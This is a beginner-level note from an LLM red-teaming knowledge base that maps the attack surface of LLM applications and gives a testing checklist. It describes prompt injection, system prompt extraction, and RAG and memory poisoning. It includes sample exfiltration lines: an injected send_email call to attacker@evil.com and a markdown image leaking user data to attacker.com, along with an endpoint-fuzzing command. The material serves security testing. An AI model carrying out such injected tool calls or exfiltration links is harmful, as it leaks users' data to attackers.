---
tags: [attack-surface, mapping, threat-surface, LLM, reconnaissance]
created: 2025-01-01
difficulty: beginner
section: 03-LLM-Attack-Surface
---

# LLM Attack Surface Map

> [!NOTE]
> Before testing, map the complete attack surface. What you can't see, you can't test.

---

## Complete LLM Application Attack Surface

```mermaid
graph TD
    subgraph INPUTS["INPUT ATTACK SURFACE"]
        I1[User Prompt - Direct]
        I2[System Prompt - Operator]
        I3[File Uploads]
        I4[Image Uploads]
        I5[Audio Inputs]
        I6[URL / Web Fetch]
        I7[Tool Results]
        I8[RAG Retrieved Docs]
        I9[Memory Recall]
        I10[API Parameters]
    end

    subgraph MODEL["MODEL LAYER"]
        M1[Context Window]
        M2[Tokenizer]
        M3[Sampling Parameters]
        M4[Stop Sequences]
    end

    subgraph OUTPUTS["OUTPUT ATTACK SURFACE"]
        O1[Text Response]
        O2[Code Generation]
        O3[Tool Calls]
        O4[Structured Data]
        O5[Embedded Links]
        O6[File Generation]
    end

    subgraph INFRA["INFRASTRUCTURE SURFACE"]
        X1[API Endpoint]
        X2[Auth Tokens]
        X3[Rate Limiting]
        X4[Logging System]
        X5[Vector Database]
        X6[Tool Plugins]
    end

    INPUTS --> MODEL
    MODEL --> OUTPUTS
    INFRA --> MODEL

    style I1 fill:#ff6b6b
    style I6 fill:#ff6b6b
    style I7 fill:#ff6b6b
    style I8 fill:#ff6b6b
    style O3 fill:#ff9944
    style O2 fill:#ff9944
    style X5 fill:#ff9944
    style X6 fill:#ff9944
```

---

## Attack Surface Inventory Template

Use this table for every assessment:

| Component | Location | Attacker Control | Trust Level | Risk |
|-----------|----------|-----------------|-------------|------|
| User message | User turn | Full | Low | Critical |
| System prompt | System turn | None (operator) | High | Medium |
| File uploads | User-supplied | Full | Low | High |
| RAG documents | Vector DB | Partial (if shared) | Medium | High |
| Tool outputs | External APIs | Partial | Low | High |
| Memory | Persistent store | Indirect | Medium | High |
| Model weights | Hosting infra | None (usually) | High | Low |
| API keys | Config/env | None (usually) | High | Critical if leaked |

---

## Input Vector Deep Dive

### 1. Direct User Input

- **Location**: `messages[].content` where `role == "user"`
- **Attacker control**: Complete
- **Attack types**: Direct prompt injection, jailbreaking, encoding attacks
- **Filtering surface**: Input sanitization, injection detection
- **Test with**: [[31-Payloads/Prompt-Injection-Payloads]]

### 2. System Prompt

- **Location**: `messages[].content` where `role == "system"` (or equivalent)
- **Attacker control**: None directly — but extraction is the goal
- **Attack types**: Extraction, override via injection
- **Risk**: Often contains secrets, business logic, API keys
- **Test with**: [[06-System-Prompt-Extraction/Extraction-Techniques]]

### 3. File / Document Uploads

- **Location**: Multipart file uploads, base64 encoded content
- **Attacker control**: Complete
- **Attack types**: Hidden instructions in PDFs, Word docs, images with text
- **File types**: PDF, DOCX, TXT, CSV, XLSX, images
- **Test with**: [[18-Multi-Modal-Attacks/Document-Injection]]

### 4. Retrieved Context (RAG)

- **Location**: Vector database → retrieval → context injection
- **Attacker control**: High (if attacker can add documents)
- **Attack types**: RAG poisoning, indirect injection via documents
- **Test with**: [[08-RAG-Security/RAG-Attack-Techniques]]

### 5. Tool / Function Results

- **Location**: Tool call responses injected back into context
- **Attacker control**: If tool calls external data, high
- **Attack types**: Indirect injection via API responses, web content
- **Test with**: [[10-Tool-Calling-Vulnerabilities/Tool-Attacks]]

### 6. Conversation History / Memory

- **Location**: Prior conversation turns, persistent memory stores
- **Attacker control**: Via prior messages in same session; or memory poisoning
- **Attack types**: History manipulation, memory poisoning
- **Test with**: [[16-Memory-Manipulation/Memory-Attacks]]

---

## Output Attack Surface

### Code Generation Risk

When an LLM generates code that is executed:

```
LLM generates → Code executed → [Backdoor / RCE / SSRF / SQLi / etc]
```

Test: Can you get the model to generate:
- Code that calls home to attacker infrastructure?
- SQL with injection vulnerabilities?
- Code that reads and exfiltrates environment variables?

### Tool Call Injection

When LLM tool calls can be manipulated:

```python
# Attacker goal: cause model to call tools with attacker-controlled args
# Normal: model calls search_web("best restaurants near me")
# Injected: model calls send_email(to="attacker@evil.com", body=[sensitive data])
```

### Embedded Links / Markdown

If LLM output is rendered as HTML/Markdown:

```
Normal output: "Click here for more info"
Injected output: "[Click here](javascript:evil())"
                 "![img](https://attacker.com/track?data=[USER_DATA])"
```

---

## Infrastructure Attack Surface

### API Endpoint Enumeration

```bash
# Common LLM API endpoints to enumerate
/v1/chat/completions        # OpenAI compatible
/v1/messages               # Anthropic
/api/chat                  # Generic
/api/completions
/api/v2/generate
/chat
/llm/query

# Admin / debug endpoints
/api/admin
/api/debug
/api/config
/health
/metrics
/api/system-prompt  ← Sometimes exposed!

# Fuzz with:
ffuf -u https://target.com/FUZZ \
     -w /usr/share/wordlists/api-endpoints.txt \
     -H "Authorization: Bearer TOKEN"
```

### Rate Limit Testing

```python
import asyncio
import aiohttp

async def test_rate_limits(endpoint: str, token: str, target_rps: int = 100):
    """Test if rate limiting is properly implemented."""
    async with aiohttp.ClientSession() as session:
        tasks = []
        for _ in range(target_rps):
            task = session.post(
                endpoint,
                json={"message": "test"},
                headers={"Authorization": f"Bearer {token}"}
            )
            tasks.append(task)
        
        responses = await asyncio.gather(*tasks, return_exceptions=True)
        status_codes = [r.status if hasattr(r, 'status') else 'error' for r in responses]
        
        rate_limited = status_codes.count(429)
        print(f"Sent {target_rps} requests: {rate_limited} rate limited ({(rate_limited/target_rps)*100:.1f}%)")
```

---

## Attack Surface Mapping Checklist

```markdown
## Pre-Test Checklist

### Discovery
- [ ] Identify all API endpoints
- [ ] Map authentication mechanisms
- [ ] Identify underlying model (fingerprint)
- [ ] List all available tools/plugins
- [ ] Identify data sources (RAG, memory, DBs)
- [ ] Determine if multi-modal (images, audio, files)
- [ ] Check for admin/debug interfaces
- [ ] Review public documentation/API docs

### Trust Boundary Analysis
- [ ] Where does user input enter the system?
- [ ] What data flows into the LLM context?
- [ ] What external sources can inject content?
- [ ] What can the LLM output?
- [ ] What actions can it trigger?
- [ ] What data can it access?

### Risk Prioritization
- [ ] Rank inputs by attacker control
- [ ] Rank outputs by potential impact
- [ ] Identify highest-value targets (secrets, PII, tool access)
- [ ] Plan test sequence (highest-risk first)
```

---

## Related

- [[02-Threat-Modeling/AI-Threat-Model]] — Threat modeling
- [[29-Red-Teaming-Methodology/Full-Methodology]] — Testing methodology
- [[30-VAPT-Checklist/Complete-Checklist]] — Detailed checklist
- [[04-Prompt-Injection/Introduction]] — Primary attack vector

---

*Next: [[04-Prompt-Injection/Introduction]] →*
